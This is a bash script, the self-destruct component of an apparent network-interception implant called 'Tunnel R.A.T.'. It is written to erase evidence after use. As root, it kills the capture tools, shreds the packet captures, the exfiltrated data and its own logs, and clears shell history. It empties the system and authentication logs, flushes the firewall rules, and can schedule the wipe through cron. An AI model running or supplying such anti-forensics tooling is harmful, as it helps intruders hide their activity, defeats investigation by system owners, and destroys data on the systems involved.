#!/bin/bash

# Tunnel R.A.T. - Self Destruct
# Wipes device clean of all evidence

TUNNEL_RAT_DIR="/opt/tunnel-rat"
USAGE="Usage: $0 --action [now|schedule|disable] [--time TIME]"

ACTION=""
SCHEDULE_TIME=""

while [[ $# -gt 0 ]]; do
    case $1 in
        --action)
            ACTION="$2"
            shift 2
            ;;
        --time)
            SCHEDULE_TIME="$2"
            shift 2
            ;;
        *)
            echo "$USAGE"
            exit 1
            ;;
    esac
done

if [ "$EUID" -ne 0 ]; then 
    echo "Error: Self-destruct requires root"
    exit 1
fi

log_message() {
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] $1"
}

destroy_now() {
    echo "========================================"
    echo "SELF-DESTRUCT INITIATED"
    echo "========================================"
    echo ""
    echo "WARNING: This will permanently delete:"
    echo "  - All PCAP capture files"
    echo "  - All logs and configuration"
    echo "  - Exfiltrated data"
    echo "  - All evidence"
    echo ""
    echo "This action cannot be undone!"
    echo ""
    read -p "Type 'DESTROY' to confirm: " CONFIRM
    
    if [ "$CONFIRM" != "DESTROY" ]; then
        echo "Self-destruct cancelled"
        exit 0
    fi
    
    log_message "[*] Self-destruct activated..."
    
    # Kill all tunnel-rat processes
    log_message "[+] Stopping services..."
    systemctl stop tunnel-rat 2>/dev/null || true
    pkill -9 bettercap 2>/dev/null || true
    pkill -9 tcpdump 2>/dev/null || true
    pkill -9 flask 2>/dev/null || true
    
    # Wipe captures
    log_message "[+] Wiping PCAP files..."
    find "$TUNNEL_RAT_DIR/captures" -type f -exec shred -vfz -n 3 {} \; 2>/dev/null || true
    
    # Wipe exfil data
    log_message "[+] Wiping exfiltrated data..."
    find "$TUNNEL_RAT_DIR/exfil" -type f -exec shred -vfz -n 3 {} \; 2>/dev/null || true
    
    # Wipe logs
    log_message "[+] Wiping logs..."
    shred -vfz -n 3 /var/log/tunnel-rat* 2>/dev/null || true
    
    # Wipe bash history
    log_message "[+] Clearing command history..."
    history -c
    cat /dev/null > ~/.bash_history
    
    # Wipe SSH keys (optional - uncomment if desired)
    # log_message "[+] Wiping SSH keys..."
    # shred -vfz -n 3 /root/.ssh/* 2>/dev/null || true
    
    # Clear syslog
    log_message "[+] Clearing system logs..."
    echo > /var/log/syslog
    echo > /var/log/auth.log
    
    # Clear iptables rules
    log_message "[+] Clearing firewall rules..."
    iptables -F
    iptables -X
    
    # Clear temporary files
    log_message "[+] Clearing temp files..."
    rm -rf /tmp/tunnel-rat* 2>/dev/null || true
    
    log_message "[✓] Self-destruct complete - device wiped"
    echo ""
    echo "========================================"
    echo "DESTRUCTION SEQUENCE COMPLETE"
    echo "All evidence has been destroyed"
    echo "========================================"
}

schedule_destruct() {
    if [ -z "$SCHEDULE_TIME" ]; then
        echo "$USAGE"
        exit 1
    fi
    
    log_message "[*] Scheduling self-destruct for $SCHEDULE_TIME..."
    
    # Parse time and create cron entry
    CRON_ENTRY="$(date -d "$SCHEDULE_TIME" '+%M %H %d %m *') /opt/tunnel-rat/scripts/self-destruct.sh --action now"
    
    (crontab -l 2>/dev/null; echo "$CRON_ENTRY") | crontab -
    
    log_message "[✓] Self-destruct scheduled for $SCHEDULE_TIME"
    log_message "[!] WARNING: Device will auto-wipe at scheduled time!"
}

disable_destruct() {
    log_message "[*] Disabling self-destruct..."
    
    # Remove from crontab
    crontab -l 2>/dev/null | grep -v self-destruct | crontab -
    
    log_message "[✓] Self-destruct disabled"
}

case "$ACTION" in
    now)
        destroy_now
        ;;
    schedule)
        schedule_destruct
        ;;
    disable)
        disable_destruct
        ;;
    *)
        echo "$USAGE"
        exit 1
        ;;
esac
